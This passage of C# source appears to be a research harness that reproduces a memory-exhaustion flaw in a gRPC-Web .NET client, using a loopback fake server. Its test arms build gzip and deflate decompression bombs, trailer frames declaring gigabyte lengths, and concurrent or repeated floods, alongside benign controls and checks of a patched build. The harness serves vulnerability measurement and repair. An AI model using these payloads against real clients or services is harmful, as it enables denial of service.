// H10 R2 - inert loopback grpc-web client trailer-limit probe (escalation cell independent re-measure).
// One process = inert fake grpc-web server (Kestrel, loopback only) + Grpc.Net.Client.Web client.
// Response bytes are synthetic; no third-party targets, no secrets, no real services.
using System.Buffers.Binary;
using System.Diagnostics;
using System.IO.Compression;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using Grpc.Core;
using Grpc.Net.Client;
using Grpc.Net.Client.Web;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.Logging;

internal static class U29Probe
{
    private static readonly int Port = int.TryParse(Environment.GetEnvironmentVariable("U29_PORT"), out var configuredPort)
        ? configuredPort
        : 43998;
    // Round-2 additions: external-endpoint mode (real proxy / middleware / static chains), loopback bind
    // address (so a containerised reverse proxy can reach the inert fake endpoint), and an RSS sampler so a
    // process killed mid-allocation still leaves a live memory-growth trace in the log.
    private static readonly string? ExternalUrl = Environment.GetEnvironmentVariable("H10_EXTERNAL_URL");
    private static readonly string BindAddress = Environment.GetEnvironmentVariable("H10_BIND") ?? "127.0.0.1";
    private static readonly bool RssSampling = Environment.GetEnvironmentVariable("H10_RSS_SAMPLE") != "0";
    // For external-endpoint arms the real component under test decides the body; the synthetic request may carry
    // an inert "x-arm" metadata header so a loopback fake endpoint (or a test double) can select the planned bytes.
    private static readonly string? ExternalArm = Environment.GetEnvironmentVariable("H10_EXTERNAL_ARM");
    private static volatile bool _sampling;
    private static long _maxRss;
    private static long _maxRssMs;
    private const string TrailerStatusOk = "grpc-status: 0\r\n";
    private static readonly byte[] ReplyPayload = { 0x11, 0x22, 0x33, 0x44 };

    private static int Main()
    {
        try
        {
            return MainAsync().GetAwaiter().GetResult();
        }
        catch (Exception ex)
        {
            Console.WriteLine("U29R2|FATAL|" + ex.GetType().FullName + "|" + OneLine(ex.Message));
            return 3;
        }
    }

    private static async Task<int> MainAsync()
    {
        var arm = Environment.GetEnvironmentVariable("U29_ARM") ?? "A_benign_plain";
        Console.WriteLine("U29R2|ARM=" + arm);
        Console.WriteLine("U29R2|RUNTIME=" + RuntimeInformation.FrameworkDescription);
        Console.WriteLine("U29R2|OS=" + RuntimeInformation.OSDescription + "|ARCH=" + RuntimeInformation.ProcessArchitecture);
        Console.WriteLine("U29R2|GC_HARD_LIMIT=" + (Environment.GetEnvironmentVariable("DOTNET_GCHeapHardLimit") ?? "(none)"));
        Console.WriteLine("U29R2|GC_TOTAL_AVAILABLE=" + GC.GetGCMemoryInfo().TotalAvailableMemoryBytes);

        PrintAssembly("Grpc.Net.Client", typeof(GrpcChannel).Assembly);
        PrintAssembly("Grpc.Net.Client.Web", typeof(GrpcWebHandler).Assembly);
        PrintAssembly("Grpc.Core.Api", typeof(Marshallers).Assembly);

        var plan = BuildPlan(arm);
        Console.WriteLine("U29R2|PLAN|KIND=" + plan.Kind
            + "|RESP_BYTES=" + plan.ResponseBody.Length
            + "|CLIENT_LIMIT=" + (plan.ClientLimit?.ToString() ?? "(default)")
            + "|RESP_GRPC_ENCODING=" + (plan.GrpcEncoding ?? "(none)")
            + "|CONCURRENCY=" + plan.Concurrency
            + "|SEQ_REPEAT=" + plan.SequentialRepeat
            + "|TEXT_MODE=" + plan.TextMode
            + "|STREAM_FRAMES=" + plan.StreamMessageFrames);
        Console.Out.Flush();

        // Inert loopback (or container-reachable) HTTP/1.1 endpoint that returns exactly the planned synthetic
        // grpc-web bytes. When H10_EXTERNAL_URL is set the client calls a real external endpoint instead
        // (reverse proxy, gRPC-Web middleware, static file server) and no in-process server is started.
        WebApplication? app = null;
        if (string.IsNullOrEmpty(ExternalUrl))
        {
            var builder = WebApplication.CreateBuilder(new WebApplicationOptions { Args = Array.Empty<string>() });
            builder.Logging.ClearProviders();
            builder.WebHost.UseUrls("http://" + BindAddress + ":" + Port);
            app = builder.Build();
            app.MapPost("/{**path}", async (HttpContext ctx) =>
            {
                await ctx.Request.Body.CopyToAsync(Stream.Null);
                ctx.Response.StatusCode = 200;
                // Text mode: the gRPC-Web client asks for application/grpc-web-text and base64-decodes the body
                // before the frame demux; binary mode: raw frames. Both feed the same GrpcWebResponseStream.
                var recover = string.Equals(ctx.Request.Headers["x-arm"].ToString(), "RECOVER_BENIGN", StringComparison.Ordinal)
                    || ctx.Request.Path.Value?.Contains("/recover", StringComparison.Ordinal) == true;
                var payloadBody = recover
                    ? Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk + "x-legit: yes\r\n")))
                    : plan.ResponseBody;
                var body = plan.TextMode
                    ? Encoding.ASCII.GetBytes(Convert.ToBase64String(payloadBody))
                    : payloadBody;
                ctx.Response.ContentType = plan.TextMode ? "application/grpc-web-text" : "application/grpc-web";
                if (plan.GrpcEncoding != null && !recover)
                {
                    ctx.Response.Headers["grpc-encoding"] = plan.GrpcEncoding;
                }
                ctx.Response.ContentLength = body.Length;
                await ctx.Response.Body.WriteAsync(body);
                Console.WriteLine("U29R2|SERVER_RESP|PATH=" + OneLine(ctx.Request.Path.Value ?? "")
                    + "|BYTES=" + body.Length + "|SHA=" + Sha(body)
                    + "|REQ_ARM=" + arm);
                Console.Out.Flush();
            });
            await app.StartAsync();
            Console.WriteLine("U29R2|SERVER_STARTED|http://" + BindAddress + ":" + Port);
            Console.Out.Flush();
        }
        else
        {
            Console.WriteLine("U29R2|EXTERNAL_URL|" + ExternalUrl);
            Console.Out.Flush();
        }

        var methodType = plan.StreamMessageFrames > 0 ? MethodType.ServerStreaming : MethodType.Unary;
        var method = new Method<byte[], byte[]>(
            methodType, "greet.Greeter", "SayHello",
            Marshallers.Create<byte[]>(b => b, d => d.ToArray()),
            Marshallers.Create<byte[]>(b => b, d => d.ToArray()));

        var handler = new GrpcWebHandler(plan.TextMode ? GrpcWebMode.GrpcWebText : GrpcWebMode.GrpcWeb, new SocketsHttpHandler());
        var options = new GrpcChannelOptions
        {
            HttpHandler = handler,
            HttpVersion = new Version(1, 1),
            HttpVersionPolicy = HttpVersionPolicy.RequestVersionOrLower
        };
        if (plan.ClientLimit.HasValue)
        {
            options.MaxReceiveMessageSize = plan.ClientLimit.Value;
        }
        // External-endpoint arms can also set the documented receive limit: it must bound the trailer path too.
        if (int.TryParse(Environment.GetEnvironmentVariable("H10_CLIENT_LIMIT"), out var clientLimitOverride))
        {
            options.MaxReceiveMessageSize = clientLimitOverride;
            Console.WriteLine("U29R2|CLIENT_LIMIT_OVERRIDE=" + clientLimitOverride);
        }

        var channelAddress = ExternalUrl ?? ("http://127.0.0.1:" + Port);
        using var channel = GrpcChannel.ForAddress(channelAddress, options);
        var invoker = channel.CreateCallInvoker();

        if (arm.StartsWith("X_recovery_", StringComparison.Ordinal))
        {
            var recoveryOutcome = await RunRecoveryAsync(channelAddress, options, method).ConfigureAwait(false);
            Console.WriteLine("U29R2|RESULT|" + arm + "|" + recoveryOutcome);
            Console.Out.Flush();
            if (app != null)
            {
                await app.StopAsync();
            }
            Environment.Exit(0);
            return 0;
        }

        Console.WriteLine("U29R2|CALL_STARTED|ARM=" + arm + "|CONCURRENCY=" + plan.Concurrency
            + "|SEQ_REPEAT=" + plan.SequentialRepeat + "|STREAM=" + (plan.StreamMessageFrames > 0)
            + "|URL=" + channelAddress);
        Console.Out.Flush();
        StartRssSampler();

        long allocBefore = GC.GetTotalAllocatedBytes(precise: true);
        var stopwatch = Stopwatch.StartNew();
        string outcome;
        if (plan.Concurrency > 1)
        {
            var tasks = new Task<string>[plan.Concurrency];
            for (var i = 0; i < plan.Concurrency; i++)
            {
                var index = i;
                tasks[i] = Task.Run(async () =>
                {
                    try
                    {
                        var call = invoker.AsyncUnaryCall(method, null, CreateCallOptions(30), new byte[] { 0x01 });
                        var reply = await call.ResponseAsync.ConfigureAwait(false);
                        return "OK" + index + "_LEN=" + reply.Length;
                    }
                    catch (Exception ex)
                    {
                        return "ERR" + index + "_" + Describe(ex);
                    }
                });
            }
            var results = await Task.WhenAll(tasks).ConfigureAwait(false);
            outcome = "CONCURRENT|" + string.Join(";", results);
        }
        else
        {
            outcome = plan.StreamMessageFrames > 0
                ? await RunStreamingAsync(invoker, method, plan.SequentialRepeat).ConfigureAwait(false)
                : await RunSingleAsync(invoker, method, plan.SequentialRepeat).ConfigureAwait(false);
        }
        stopwatch.Stop();
        long allocAfter = GC.GetTotalAllocatedBytes(precise: true);
        long peakWorkingSet = 0;
        try { peakWorkingSet = Process.GetCurrentProcess().PeakWorkingSet64; } catch { }
        StopRssSampler();
        Console.WriteLine("U29R2|RESULT|" + arm + "|" + outcome
            + "|ALLOC_DELTA=" + (allocAfter - allocBefore)
            + "|ELAPSED_MS=" + stopwatch.ElapsedMilliseconds
            + "|PEAK_WORKING_SET=" + peakWorkingSet
            + "|MAX_SAMPLED_RSS=" + Interlocked.Read(ref _maxRss)
            + "|MAX_SAMPLED_RSS_AT_MS=" + Interlocked.Read(ref _maxRssMs)
            + "|GC_TOTAL_AVAILABLE=" + GC.GetGCMemoryInfo().TotalAvailableMemoryBytes
            + "|GC_HEAP_SIZE=" + GC.GetGCMemoryInfo().HeapSizeBytes + "|GC_TOTAL_COMMITTED=" + GC.GetGCMemoryInfo().TotalCommittedBytes);
        Console.Out.Flush();

        if (app != null)
        {
            await app.StopAsync();
        }
        Environment.Exit(0);
        return 0;
    }

    // Recovery control: one hostile call (expected to OOM under a constrained heap) followed by one benign
    // call in the same process and on the same channel configuration. Proves the managed failure is catchable
    // and the client process is not wedged (the honest counterweight to the kernel-kill arms).
    private static async Task<string> RunRecoveryAsync(string channelAddress, GrpcChannelOptions options, Method<byte[], byte[]> method)
    {
        var parts = new List<string>();
        using (var hostileChannel = GrpcChannel.ForAddress(channelAddress + "/hostile", options))
        {
            var invoker = hostileChannel.CreateCallInvoker();
            try
            {
                var call = invoker.AsyncUnaryCall(method, null, CreateCallOptions(120), new byte[] { 0x01 });
                await call.ResponseAsync.ConfigureAwait(false);
                parts.Add("HOSTILE_UNEXPECTED_SUCCESS");
            }
            catch (Exception ex)
            {
                parts.Add("HOSTILE_EXPECTED_FAILURE|" + Describe(ex));
            }
        }
        var allocBefore = GC.GetTotalAllocatedBytes(precise: true);
        using (var benignChannel = GrpcChannel.ForAddress(channelAddress, options))
        {
            var invoker = benignChannel.CreateCallInvoker();
            try
            {
                var recoverHeaders = new Metadata { { "x-arm", "RECOVER_BENIGN" } };
                var call = invoker.AsyncUnaryCall(method, null, new CallOptions(deadline: DateTime.UtcNow.AddSeconds(30), headers: recoverHeaders), new byte[] { 0x01 });
                var reply = await call.ResponseAsync.ConfigureAwait(false);
                var trailers = call.GetTrailers();
                parts.Add("RECOVERY_BENIGN|SUCCESS|REPLY_LEN=" + reply.Length
                    + "|TRAILERS_COUNT=" + trailers.Count + "|STATUS=" + call.GetStatus().StatusCode);
            }
            catch (Exception ex)
            {
                parts.Add("RECOVERY_BENIGN|FAILED|" + Describe(ex));
            }
        }
        var allocAfter = GC.GetTotalAllocatedBytes(precise: true);
        parts.Add("ALLOC_DELTA=" + (allocAfter - allocBefore));
        return string.Join(";;", parts);
    }

    private static void StartRssSampler()
    {
        if (!RssSampling)
        {
            return;
        }
        _sampling = true;
        var thread = new Thread(() =>
        {
            var sw = Stopwatch.StartNew();
            while (_sampling)
            {
                try
                {
                    using var process = Process.GetCurrentProcess();
                    process.Refresh();
                    var ws = process.WorkingSet64;
                    var peak = process.PeakWorkingSet64;
                    var when = sw.ElapsedMilliseconds;
                    if (ws > Interlocked.Read(ref _maxRss))
                    {
                        Interlocked.Exchange(ref _maxRss, ws);
                        Interlocked.Exchange(ref _maxRssMs, when);
                    }
                    Console.WriteLine("U29R2|RSS_SAMPLE|T_MS=" + when + "|WS=" + ws + "|PEAK=" + peak);
                    Console.Out.Flush();
                }
                catch
                {
                }
                Thread.Sleep(200);
            }
        })
        { IsBackground = true };
        thread.Start();
    }

    private static void StopRssSampler()
    {
        _sampling = false;
    }

    private static CallOptions CreateCallOptions(int timeoutSeconds)
    {
        var headers = new Metadata();
        if (!string.IsNullOrEmpty(ExternalArm))
        {
            headers.Add("x-arm", ExternalArm);
        }
        return new CallOptions(deadline: DateTime.UtcNow.AddSeconds(timeoutSeconds), headers: headers);
    }

    // Runs the call plan.SequentialRepeat times (1 = normal single call) and returns a compact outcome string.
    private static async Task<string> RunSingleAsync(CallInvoker invoker, Method<byte[], byte[]> method, int repeat)
    {
        var parts = new List<string>();
        for (var i = 0; i < repeat; i++)
        {
            try
            {
                var call = invoker.AsyncUnaryCall(method, null, CreateCallOptions(30), new byte[] { 0x01 });
                var reply = await call.ResponseAsync.ConfigureAwait(false);
                var trailers = call.GetTrailers();
                var keys = new List<string>();
                foreach (var entry in trailers)
                {
                    if (keys.Count < 6)
                    {
                        keys.Add(entry.Key);
                    }
                }
                parts.Add("SUCCESS|REPLY_LEN=" + reply.Length
                    + "|REPLY_SHA=" + Sha(reply)
                    + "|TRAILERS_COUNT=" + trailers.Count
                    + "|TRAILER_KEYS=" + string.Join(",", keys)
                    + "|STATUS=" + call.GetStatus().StatusCode);
            }
            catch (Exception ex)
            {
                parts.Add(Describe(ex));
            }
        }
        return string.Join(";;", parts);
    }

    private static async Task<string> RunStreamingAsync(CallInvoker invoker, Method<byte[], byte[]> method, int repeat)
    {
        var parts = new List<string>();
        for (var i = 0; i < repeat; i++)
        {
            try
            {
                var call = invoker.AsyncServerStreamingCall(method, null, CreateCallOptions(30), new byte[] { 0x01 });
                var messages = 0;
                long totalBytes = 0;
                while (await call.ResponseStream.MoveNext(CancellationToken.None).ConfigureAwait(false))
                {
                    messages++;
                    totalBytes += call.ResponseStream.Current.Length;
                }
                var trailers = call.GetTrailers();
                parts.Add("SUCCESS|STREAM_MESSAGES=" + messages
                    + "|STREAM_BYTES=" + totalBytes
                    + "|TRAILERS_COUNT=" + trailers.Count
                    + "|STATUS=" + call.GetStatus().StatusCode);
            }
            catch (Exception ex)
            {
                parts.Add(Describe(ex));
            }
        }
        return string.Join(";;", parts);
    }

    private static string Describe(Exception ex)
    {
        var text = "EXCEPTION|TYPE=" + ex.GetType().FullName + "|MSG=" + OneLine(ex.Message);
        if (ex is RpcException rpc)
        {
            text += "|STATUS=" + rpc.StatusCode + "|DETAIL=" + OneLine(rpc.Status.Detail);
        }
        if (ex is OutOfMemoryException)
        {
            text += "|OUT_OF_MEMORY=TRUE";
        }
        return text;
    }

    private sealed class Plan
    {
        public string Kind = "(unknown)";
        public byte[] ResponseBody = Array.Empty<byte>();
        public int? ClientLimit;
        public string? GrpcEncoding;
        public int Concurrency = 1;
        public int SequentialRepeat = 1;
        public bool TextMode;
        public int StreamMessageFrames = 0;
    }

    private static Plan BuildPlan(string arm)
    {
        // "T_..." arms are the same plan as their binary-mode sibling but delivered as application/grpc-web-text
        // (base64 body, Base64ResponseStream in the client before GrpcWebResponseStream). "R_T_..." is the
        // text-mode variant of a repair-viability arm.
        var textMode = false;
        var requested = arm;
        if (arm.StartsWith("T_", StringComparison.Ordinal))
        {
            textMode = true;
            requested = arm.Substring(2);
        }
        else if (arm.StartsWith("R_T_", StringComparison.Ordinal))
        {
            textMode = true;
            requested = "R_" + arm.Substring(4);
        }

        var plan = BuildPlanCore(requested);
        if (textMode)
        {
            plan.TextMode = true;
            plan.Kind = "text-mode(base64): " + plan.Kind;
        }
        return plan;
    }

    private static Plan BuildPlanCore(string arm)
    {
        // ---- round-2 arms: external endpoint call (real reverse proxy / gRPC-Web middleware / static file
        // server). The response body is produced outside this process by the real component under test. ----
        if (arm.StartsWith("EX_", StringComparison.Ordinal))
        {
            var external = new Plan
            {
                Kind = "external endpoint call (H10_EXTERNAL_URL supplies the real component; synthetic bytes only)"
            };
            if (arm.Contains("_T_", StringComparison.Ordinal) || arm.EndsWith("_TEXT", StringComparison.Ordinal))
            {
                external.TextMode = true;
            }
            if (arm.StartsWith("EX_STREAM_", StringComparison.Ordinal))
            {
                external.StreamMessageFrames = 2;
            }
            if (arm.Contains("LIMIT_1K", StringComparison.Ordinal) || arm.Contains("LIMIT_1024", StringComparison.Ordinal))
            {
                external.ClientLimit = 1024;
            }
            var concMarker = arm.IndexOf("_CONC", StringComparison.Ordinal);
            if (concMarker >= 0)
            {
                var conc = ParseTrailingInt(arm.Substring(concMarker + "_CONC".Length));
                if (conc > 1)
                {
                    external.Concurrency = conc;
                }
            }
            return external;
        }

        // ---- round-2 arms: concurrency / sustained-capacity sweeps of the unguarded trailer path ----
        if (arm.StartsWith("X_conc", StringComparison.Ordinal))
        {
            var concurrency = ParseTrailingInt(arm.Substring("X_conc".Length));
            if (arm.EndsWith("_E_bomb", StringComparison.Ordinal))
            {
                var compressionBomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = concurrency + " concurrent compressed trailer bombs (~512 MiB expanded each)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, compressionBomb)),
                    GrpcEncoding = "gzip",
                    Concurrency = concurrency
                };
            }
            if (arm.EndsWith("_E_bomb_1G", StringComparison.Ordinal))
            {
                var compressionBomb = GzipZeros(1024L * 1024 * 1024);
                return new Plan
                {
                    Kind = concurrency + " concurrent compressed trailer bombs (~1 GiB expanded each)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, compressionBomb)),
                    GrpcEncoding = "gzip",
                    Concurrency = concurrency
                };
            }
            if (arm.EndsWith("_D_1GB", StringComparison.Ordinal))
            {
                return new Plan
                {
                    Kind = concurrency + " concurrent trailer frames declaring length 1e9",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000)),
                    Concurrency = concurrency
                };
            }
            if (arm.EndsWith("_benign", StringComparison.Ordinal))
            {
                return new Plan
                {
                    Kind = concurrency + " concurrent benign unary calls (control)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk + "x-legit: yes\r\n"))),
                    Concurrency = concurrency
                };
            }
            if (arm.EndsWith("_msg_guard", StringComparison.Ordinal))
            {
                var messageBomb = GzipZeros(2L * 1024 * 1024);
                return new Plan
                {
                    Kind = concurrency + " concurrent compressed messages over the receive limit (sibling guard control)",
                    ResponseBody = Concat(MessageHeader(compressed: true, length: messageBomb.Length), messageBomb),
                    ClientLimit = 1024 * 1024,
                    GrpcEncoding = "gzip",
                    Concurrency = concurrency
                };
            }
        }

        switch (arm)
        {
            // ---- round-2 repair/recovery and sustained arms ----
            case "X_recovery_D":
                return new Plan
                {
                    Kind = "recovery: hostile declared-1e9 trailer then benign call in the same process",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000))
                };

            case "X_recovery_E":
            {
                var compressionBomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "recovery: hostile compressed trailer bomb then benign call in the same process",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, compressionBomb)),
                    GrpcEncoding = "gzip"
                };
            }

            case "X_sustained_E_bomb_30":
            {
                var compressionBomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "30 sequential compressed trailer bombs (~512 MiB expanded each)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, compressionBomb)),
                    GrpcEncoding = "gzip",
                    SequentialRepeat = 30
                };
            }

            case "X_sustained_E_bomb_60":
            {
                var compressionBomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "60 sequential compressed trailer bombs (~512 MiB expanded each)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, compressionBomb)),
                    GrpcEncoding = "gzip",
                    SequentialRepeat = 60
                };
            }

            case "X_seq100_D_1GB":
                return new Plan
                {
                    Kind = "100 sequential declared-1e9 trailer frames (allocation-churn availability)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000)),
                    SequentialRepeat = 100
                };

            default:
                return BuildPlanCoreLegacy(arm);
        }
    }

    private static Plan BuildPlanCoreLegacy(string arm)
    {
        switch (arm)
        {
            case "A_benign_plain":
            case "A2_benign_plain_heapcap":
            case "D3_trailer_len_small_recovery":
                return new Plan
                {
                    Kind = "benign message+custom plain trailer",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk + "x-legit: yes\r\n"))),
                    GrpcEncoding = null
                };

            case "A_malformed_trailer":
                // One-factor vs A: only the trailer content is not a valid header block.
                return new Plan
                {
                    Kind = "malformed trailer content (parse-path positive control)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, Encoding.ASCII.GetBytes("BROKEN\r\n"))),
                    GrpcEncoding = null
                };

            case "G_legit_8k_trailer":
                // One-factor vs A: a large but legitimate trailer block (~8 KiB of metadata).
                return new Plan
                {
                    Kind = "benign message + 8 KiB legitimate trailer block",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, TrailerExactSize(8 * 1024))),
                    GrpcEncoding = null
                };

            case "G_legit_compressed_trailer":
            {
                var legit = TrailerExactSize(2 * 1024);
                return new Plan
                {
                    Kind = "benign message + small compressed legitimate trailer",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, GzipBytes(legit))),
                    GrpcEncoding = "gzip"
                };
            }

            case "B_msg_over_limit":
                // One-factor: message-length header only (1,000,000 B) vs client limit 1,024 B.
                return new Plan
                {
                    Kind = "message length header over configured limit",
                    ResponseBody = MessageHeader(compressed: false, length: 1_000_000),
                    ClientLimit = 1024
                };

            case "C_compressed_msg_over_limit":
            {
                // Same class as public fix #2780: compressed message that expands past the limit.
                var bomb = GzipZeros(2L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed message expands over limit (message path)",
                    ResponseBody = Concat(MessageHeader(compressed: true, length: bomb.Length), bomb),
                    ClientLimit = 1024 * 1024,
                    GrpcEncoding = "gzip"
                };
            }

            case "C2_reverse_compressed_msg_accepted":
            {
                // Reverse/recovery of arm C: same response bytes, limit raised to 4 MiB.
                var bomb = GzipZeros(2L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed message accepted after limit raised (reverse of C)",
                    ResponseBody = Concat(
                        MessageHeader(compressed: true, length: bomb.Length),
                        bomb,
                        TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk))),
                    ClientLimit = 4 * 1024 * 1024,
                    GrpcEncoding = "gzip"
                };
            }

            case "F_compressed_trailer_benign":
            case "F2_compressed_trailer_benign_heapcap":
            {
                var compressedTrailer = GzipBytes(Encoding.ASCII.GetBytes(TrailerStatusOk));
                return new Plan
                {
                    Kind = "compressed trailer frame, small (grpc-web trailer path)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, compressedTrailer)),
                    GrpcEncoding = "gzip"
                };
            }

            case "D_trailer_len_1GB_default":
            case "D2_trailer_len_1GB_heapcap":
            case "G_conc2_trailer_1GB":
            case "G_conc4_trailer_1GB":
            case "G_conc6_trailer_1GB":
            case "G_seq4_trailer_1GB":
                // One-factor vs A: trailer frame declares 1,000,000,000 B, payload absent.
                return new Plan
                {
                    Kind = "trailer frame declared length 1e9, no payload",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000)),
                    Concurrency = arm switch
                    {
                        "G_conc2_trailer_1GB" => 2,
                        "G_conc4_trailer_1GB" => 4,
                        "G_conc6_trailer_1GB" => 6,
                        _ => 1
                    },
                    SequentialRepeat = arm == "G_seq4_trailer_1GB" ? 4 : 1
                };

            case "D_limit_1024":
                // Same hostile bytes as D, but the application configured the documented receive limit.
                return new Plan
                {
                    Kind = "trailer frame declared length 1e9 with client MaxReceiveMessageSize=1024",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000)),
                    ClientLimit = 1024
                };

            case "D_maxint_trailer_len":
                // Upper bound of the 32-bit declared length field.
                return new Plan
                {
                    Kind = "trailer frame declared length int.MaxValue, no payload",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: int.MaxValue))
                };

            case "E_compressed_trailer_bomb_default":
            case "E2_compressed_trailer_bomb_heapcap":
            {
                // grpc-web trailer path decompression: ~512 KiB compressed, 512 MiB expanded.
                var bomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed trailer frame expands to 512 MiB (grpc-web trailer path)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "gzip"
                };
            }

            case "E_limit_1024":
            {
                var bomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed trailer bomb with client MaxReceiveMessageSize=1024",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    ClientLimit = 1024,
                    GrpcEncoding = "gzip"
                };
            }

            case "E_deflate_bomb":
            {
                // Second compression handler branch of the same unbounded decompression site.
                var bomb = DeflateZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed trailer frame (deflate) expands to 512 MiB",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "deflate"
                };
            }

            case "E_bomb_1G":
            {
                // Ceiling-mapping arm: ~1 MiB on the wire expands to 1 GiB, then the decompressed result is
                // copied again by ToArray() (~2 GiB managed allocation from a ~1 MiB response).
                var bomb = GzipZeros(1024L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed trailer frame expands to 1 GiB (~1 MiB response)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "gzip"
                };
            }

            case "E_bomb_2G":
            {
                // Ceiling-mapping arm: ~2 MiB on the wire expands to 2 GiB (~4 GiB managed allocation).
                var bomb = GzipZeros(2048L * 1024 * 1024);
                return new Plan
                {
                    Kind = "compressed trailer frame expands to 2 GiB (~2 MiB response)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "gzip"
                };
            }

            case "G_conc8_trailer_1GB":
                // Eight in-flight calls of the length arm (concurrency amplification of the same primitive).
                return new Plan
                {
                    Kind = "8 concurrent trailer frames each declaring length 1e9",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000)),
                    Concurrency = 8
                };

            case "G_conc2_E_bomb":
            case "G_conc4_E_bomb":
            {
                // Concurrent decompression bombs: the sustained/concurrent-availability arm.
                var bomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = (arm == "G_conc2_E_bomb" ? "2" : "4") + " concurrent compressed trailer bombs (each ~512 MiB expanded)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "gzip",
                    Concurrency = arm == "G_conc2_E_bomb" ? 2 : 4
                };
            }

            case "G_seq10_E_bomb":
            {
                // Sustained sequence of decompression bombs in one client process.
                var bomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "10 sequential compressed trailer bombs (~512 MiB expanded each)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "gzip",
                    SequentialRepeat = 10
                };
            }

            case "D_trailer_len_2GB":
                // Declared length near the int.MaxValue ceiling but still below the single-array limit.
                return new Plan
                {
                    Kind = "trailer frame declared length 2,000,000,000, no payload",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 2_000_000_000))
                };

            case "S_stream_benign":
            case "S_stream_D_1GB":
            case "S_stream_E_bomb":
            {
                // Server-streaming call shape: two message frames then the trailer frame; the trailer frame is
                // read when the stream completes, so the same unbounded site is reached on a streaming call.
                var frame = MessageFrame(ReplyPayload);
                var content = arm switch
                {
                    "S_stream_D_1GB" => Concat(frame, frame, TrailerHeader(length: 1_000_000_000)),
                    "S_stream_E_bomb" => Concat(frame, frame, TrailerFrame(compressed: true, GzipZeros(512L * 1024 * 1024))),
                    _ => Concat(frame, frame, TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk + "x-legit: yes\r\n")))
                };
                return new Plan
                {
                    Kind = "server-streaming: " + arm,
                    ResponseBody = content,
                    GrpcEncoding = arm == "S_stream_E_bomb" ? "gzip" : null,
                    StreamMessageFrames = 2
                };
            }

            // ---- repair-viability arms (patched Grpc.Net.Client.Web build) ----
            case "R_A_benign":
            case "R_A2_benign_heapcap":
                return new Plan
                {
                    Kind = "repair: benign message+plain trailer",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk + "x-legit: yes\r\n"))),
                    GrpcEncoding = null
                };

            case "R_G_legit_8k":
                return new Plan
                {
                    Kind = "repair: 8 KiB legitimate trailer block accepted",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, TrailerExactSize(8 * 1024))),
                    GrpcEncoding = null
                };

            case "R_G_legit_60k":
                return new Plan
                {
                    Kind = "repair: 60 KiB legitimate trailer block accepted (below cap)",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, TrailerExactSize(60 * 1024))),
                    GrpcEncoding = null
                };

            case "R_G_legit_compressed":
                return new Plan
                {
                    Kind = "repair: compressed legitimate trailer accepted",
